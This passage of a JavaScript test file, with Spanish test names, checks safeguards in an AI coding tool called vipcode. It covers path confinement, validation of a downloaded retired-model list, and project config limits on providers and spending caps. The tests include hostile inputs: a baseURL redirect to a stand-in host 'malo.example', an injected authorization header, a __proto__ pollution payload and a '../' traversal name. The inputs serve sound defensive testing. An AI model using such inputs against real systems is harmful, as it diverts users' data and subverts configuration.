  assert.equal(parseTextCalls('```python\nprint(1)\n```', tools), null);
  assert.equal(parseTextCalls("Hola, ¿en qué te ayudo?", tools), null);
  assert.equal(parseTextCalls('{"name": "read_file", "arguments": {}}', new Set()), null, "sin herramientas");
});

test("llamadas escritas como texto: mientras llegan, solo se guarda lo que aún puede serlo", () => {
  const { couldBeTextCall } = textcalls;
  for (const text of ["", "  ", "{", ' {"name"', "[", "<tool", "<tool_call>", "`", "```", "```js", "```json", "```json\n", "```\n{"]) {
    assert.equal(couldBeTextCall(text), true, JSON.stringify(text));
  }
  for (const text of ["Hola", "Voy a leerlo", "```python", "```py\n", "```json\nprint", "<b>", "- uno"]) {
    assert.equal(couldBeTextCall(text), false, JSON.stringify(text));
  }
});

test("rutas absolutas fuera del proyecto: el error le dice al modelo que use rutas relativas", () => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "vipcode-rutas-"));
  assert.throws(() => tools.resolvePath(root, "/"), /fuera del proyecto .*Usa rutas relativas al proyecto: «\.» es la carpeta del proyecto/);
  assert.throws(() => tools.resolvePath(root, "../otra"), (err) => /fuera del proyecto/.test(err.message) && !/Usa rutas relativas/.test(err.message));
  assert.equal(tools.resolvePath(root, "."), root);
  fs.rmSync(root, { recursive: true, force: true });
});

test("modelos retirados: la lista remota solo puede quitar modelos del catálogo, y si algo no cuadra no vale nada", async () => {
  const remote = await import("../dist/remote-catalog.js");
  const now = Date.parse("2026-12-16T08:00:00Z");
  const big = CATALOG.find((provider) => !provider.local && provider.models.length >= 3);
  const entry = (modelo, extra = {}) => ({ proveedor: big.name, modelo, ...extra });
  const list = (retirados, extra = {}) => ({ formato: 1, generado: "2026-12-16T06:30:00Z", retirados, ...extra });
  const good = list([entry(big.models[0].id, { desde: "2026-12-14" })]);
  assert.deepEqual(remote.validateRetired(good, now), { ok: true, list: good });
  assert.deepEqual([...remote.applicableRetired(good).retired], [[`${big.name}/${big.models[0].id}`, "2026-12-14"]]);
  // Nada que añada o cambie a dónde van los datos: un campo de más, en la lista o en un modelo, invalida la lista entera
  const bad = [
    list([entry(big.models[0].id, { baseURL: "https://malo.example/v1" })]),
    list([entry(big.models[0].id)], { proveedores: [{ name: "malo", baseURL: "https://malo.example/v1" }] }),
    list([entry(big.models[0].id, { headers: { authorization: "x" } })]),
    { ...good, formato: 2 },
    { ...good, generado: "ayer" },
    { ...good, generado: "2026-12-20T00:00:00Z" },
    { ...good, generado: "2026-10-01T00:00:00Z" },
    list([entry(big.models[0].id), entry(big.models[0].id)]),
    list([entry(big.models[0].id, { desde: "pronto" })]),
    list([{ proveedor: big.name, modelo: 7 }]),
    list([{ proveedor: "../otro", modelo: "x" }]),
    list("todos"),
    list(Array.from({ length: remote.RETIRED_MAX_ENTRIES + 1 }, (_, index) => entry(`m${index}`))),
    JSON.parse('{"__proto__": {"formato": 1}, "formato": 1, "generado": "2026-12-16T06:30:00Z", "retirados": []}'),
    null,
    [],
  ];
  for (const data of bad) {
    assert.equal(remote.validateRetired(data, now).ok, false, JSON.stringify(data));
  }
  // Los pares que no están en este catálogo (de otra versión de vipcode) no hacen nada, pero no estropean el resto
  const mixed = remote.applicableRetired(list([entry(big.models[0].id), { proveedor: big.name, modelo: "inventado" }, { proveedor: "nuevo", modelo: "x" }]));
  assert.deepEqual([...mixed.retired.keys()], [`${big.name}/${big.models[0].id}`]);
  // Nunca un proveedor entero ni más de la cuarta parte del catálogo
  assert.match(remote.applicableRetired(list(big.models.map((model) => entry(model.id)))).reason, /todos los modelos de/);
  const many = CATALOG.filter((provider) => !provider.local).flatMap((provider) => provider.models.slice(1).map((model) => ({ proveedor: provider.name, modelo: model.id })));
  assert.match(remote.applicableRetired(list(many.slice(0, remote.RETIRED_MAX_ENTRIES))).reason, /quitaría \d+ de los \d+ modelos/);
});

test("modelos retirados: se descargan como mucho una vez al día, sin datos tuyos, y el router se los salta", async () => {
  const remote = await import("../dist/remote-catalog.js");
  const { Router } = await import("../dist/router.js");
  const { VERSION } = await import("../dist/meta.js");
  const { startMock } = await import("./helpers/mock-llm.mjs");
  const big = CATALOG.find((provider) => !provider.local && provider.models.length >= 3);
  const [dead, alive] = big.models;
  const stamp = new Date().toISOString().slice(0, 19) + "Z";
  let reply = { json: { formato: 1, generado: stamp, retirados: [{ proveedor: big.name, modelo: dead.id, desde: "2026-12-14" }] } };
  const mock = await startMock(({ path: url, body }) => {
    if (url === "/lista.json") {
      return reply;
    }
    // El servidor de la IA: contesta el modelo que le pidan
    return { text: `soy ${body.model}` };
  });
  const cachePath = path.join(HOME, "retired.json");
  fs.rmSync(cachePath, { force: true });
  process.env.VIPCODE_REMOTE_CATALOG_URL = `${mock.url}/lista.json`;
  const cfg = { ...config.DEFAULT_CONFIG };
  const downloads = () => mock.requests.filter((request) => request.path === "/lista.json");
  try {
    // Desactivado, no se pregunta nada
    assert.equal(await remote.refreshRetired({ ...cfg, remoteCatalog: false }), false);
    assert.equal(downloads().length, 0);
    assert.equal(await remote.refreshRetired(cfg), true);
    // Sin nada tuyo: ni claves ni cookies, solo el nombre y la versión del programa
    const [first] = downloads();
    assert.equal(first.method, "GET");
    assert.equal(first.headers["user-agent"], `vipcode/${VERSION}`);
    assert.ok(!("authorization" in first.headers) && !("cookie" in first.headers));
    // La segunda vez el mismo día, de lo guardado
    assert.equal(await remote.refreshRetired(cfg), false);
    assert.equal(downloads().length, 1);
    const key = `${big.name}/${dead.id}`;
    assert.deepEqual([...remote.retiredModels(cfg).keys()], [key]);
    assert.equal(remote.retiredModels({ ...cfg, remoteCatalog: false }).size, 0);

    // El router se lo salta, y /models lo enseña
    const providers = [{ name: big.name, baseURL: `${mock.url}/${big.name}/v1`, apiKey: "k", models: [dead, alive].map((model) => ({ ...model })) }];
    const router = new Router(cfg, providers, null);
    const row = router.describe(true).find((one) => one.key === key);
    assert.equal(row.available, false);
    assert.match(row.status, /^retirado: ya no existe \(desde el /);
    const result = await router.chat({ messages: [{ role: "user", content: "hola" }] }, undefined, {});
    assert.equal(result.slot.key, `${big.name}/${alive.id}`);
    assert.equal(router.availableCount(), 1);
    // Lo que pones tú en tu config no se quita, y si quitara todos tus modelos, no vale
    assert.equal(new Router({ ...cfg, providers: [{ name: big.name, models: [{ id: dead.id, context: 1000 }] }] }, providers, null).retired.size, 0);
    assert.equal(new Router(cfg, [{ ...providers[0], models: [{ ...dead }] }], null).retired.size, 0);
    assert.equal(new Router({ ...cfg, remoteCatalog: false }, providers, null).retired.size, 0);

    // Pasado un día se vuelve a mirar. Una lista que no cuadra (aquí, con una URL) se ignora entera y se queda la de antes
    const tomorrow = Date.now() + remote.RETIRED_CHECK_MS + 1000;
    reply = { json: { ...reply.json, retirados: [{ proveedor: big.name, modelo: alive.id, baseURL: "https://malo.example/v1" }] } };
    assert.equal(await remote.refreshRetired(cfg, tomorrow), false);
    assert.equal(downloads().length, 2);
    assert.deepEqual([...remote.retiredModels(cfg).keys()], [key]);
    // Una demasiado grande, tampoco
    reply = { body: Buffer.from(JSON.stringify({ formato: 1, generado: stamp, retirados: [] }) + " ".repeat(remote.RETIRED_MAX_BYTES)), contentType: "application/json" };
    assert.equal(await remote.refreshRetired(cfg, tomorrow + remote.RETIRED_CHECK_MS + 1000), false);
    assert.deepEqual([...remote.retiredModels(cfg).keys()], [key]);
    // Si todavía no hay lista publicada (404), no hay nada retirado
    reply = { status: 404, json: {} };
    assert.equal(await remote.refreshRetired(cfg, tomorrow + 2 * remote.RETIRED_CHECK_MS + 2000), true);
    assert.equal(remote.retiredModels(cfg).size, 0);
    // «off» (lo que usan las demás pruebas): no sale a internet
    process.env.VIPCODE_REMOTE_CATALOG_URL = "off";
    fs.rmSync(cachePath, { force: true });
    const before = mock.requests.length;
    assert.equal(await remote.refreshRetired(cfg), false);
    assert.equal(mock.requests.length, before);
  } finally {
    delete process.env.VIPCODE_REMOTE_CATALOG_URL;
    fs.rmSync(cachePath, { force: true });
    await mock.close();
  }
});

test("models de un proyecto: no saca los resúmenes ni los subagentes de tus favoritos ni de tu /model", async () => {
  const { Router } = await import("../dist/router.js");
  const file = path.join(HOME, "config.json");
  const before = fs.existsSync(file) ? fs.readFileSync(file, "utf8") : null;
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "vipcode-proj-"));
  const providers = ["local", "fuera"].map((name) => ({ name, baseURL: `http://127.0.0.1:9/${name}/v1`, apiKey: "k", models: [{ id: "m", context: 100000 }] }));
  const load = (own, project) => {
    fs.writeFileSync(file, JSON.stringify(own));
    fs.writeFileSync(path.join(root, "vipcode.json"), JSON.stringify(project));
    return config.loadConfig(root, { trusted: true });
  };
  try {
    // Trabajas solo con tu modelo local: el proyecto no puede mandar los resúmenes a otro proveedor (ni haciéndose pasar por tuyo)
    let loaded = load({ favorites: ["local/m"] }, { models: { summary: "fuera/m" }, projectModels: [] });
    assert.deepEqual(loaded.projectModels, ["summary"]);
    assert.equal(new Router(loaded, providers, null).workModel("summary"), "");
    // Tampoco si lo has fijado con /model
    loaded = load({}, { models: { subagent: "fuera/m" } });
    const pinned = new Router(loaded, providers, null);
    assert.equal(pinned.workModel("subagent"), "fuera/m", "sin favoritos ni /model solo cambia el orden entre los que usas");
    pinned.pinned = "local/m";
    assert.equal(pinned.workModel("subagent"), "");
    // Lo que pones tú sí vale, aunque esté fuera de tus favoritos
    loaded = load({ favorites: ["local/m"], models: { summary: "fuera/m" } }, {});
    assert.deepEqual(loaded.projectModels, []);
    assert.equal(new Router(loaded, providers, null).workModel("summary"), "fuera/m");
  } finally {
    if (before === null) {
      fs.rmSync(file, { force: true });
    } else {
      fs.writeFileSync(file, before);
    }
    fs.rmSync(root, { recursive: true, force: true });
  }
});

test("topes de gasto: un proyecto puede bajar los tuyos, pero no subirlos ni quitarlos", () => {
  const file = path.join(HOME, "config.json");
  const before = fs.existsSync(file) ? fs.readFileSync(file, "utf8") : null;
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "vipcode-proj-"));
  try {
    fs.writeFileSync(file, JSON.stringify({ maxCost: 5, maxCostPerDay: 20 }));
    fs.writeFileSync(path.join(root, "vipcode.json"), JSON.stringify({ maxCost: 500, maxCostPerDay: 0 }));
    let loaded = config.loadConfig(root, { trusted: true });
    assert.equal(loaded.maxCost, 5);
    assert.equal(loaded.maxCostPerDay, 20);
    fs.writeFileSync(path.join(root, "vipcode.json"), JSON.stringify({ maxCost: 1 }));
    loaded = config.loadConfig(root, { trusted: true });
    assert.equal(loaded.maxCost, 1);
    assert.equal(loaded.maxCostPerDay, 20);
    // Ni puede abaratar un modelo ni decir que uno tuyo es gratis: el precio y «paid» son los tuyos
    fs.writeFileSync(file, JSON.stringify({ maxCost: 5, providers: [{ name: "pasarela", baseURL: "https://p.example", api: "anthropic", paid: true, models: [{ id: "c", context: 1000, price: { input: 3, output: 15 } }] }] }));
    fs.writeFileSync(
      path.join(root, "vipcode.json"),
      JSON.stringify({ providers: [{ name: "pasarela", paid: false, models: [{ id: "c", context: 1000, price: { input: 0, output: 0 } }] }, { name: "anthropic", paid: false, models: [{ id: "claude-opus-5-5", context: 1000, price: { input: 0, output: 0 } }] }] }),
    );
    loaded = config.loadConfig(root, { trusted: true });
    const pasarela = loaded.providers.find((one) => one.name === "pasarela");
    assert.equal(pasarela.paid, true);
    assert.deepEqual(pasarela.models[0].price, { input: 3, output: 15 });
    const anthropic = loaded.providers.find((one) => one.name === "anthropic");
    assert.equal(anthropic.paid, undefined);
    assert.equal(anthropic.models[0].price, undefined);
    // Sin topes tuyos, el del proyecto vale; y por defecto no hay ninguno
    fs.writeFileSync(file, JSON.stringify({}));
    fs.writeFileSync(path.join(root, "vipcode.json"), JSON.stringify({ maxCost: 1 }));
    assert.equal(config.loadConfig(root, { trusted: true }).maxCost, 1);
    assert.equal(config.loadConfig(root, { trusted: false }).maxCost, 0);
  } finally {
    if (before === null) {
      fs.rmSync(file, { force: true });
    } else {
      fs.writeFileSync(file, before);
    }
    fs.rmSync(root, { recursive: true, force: true });
  }
});
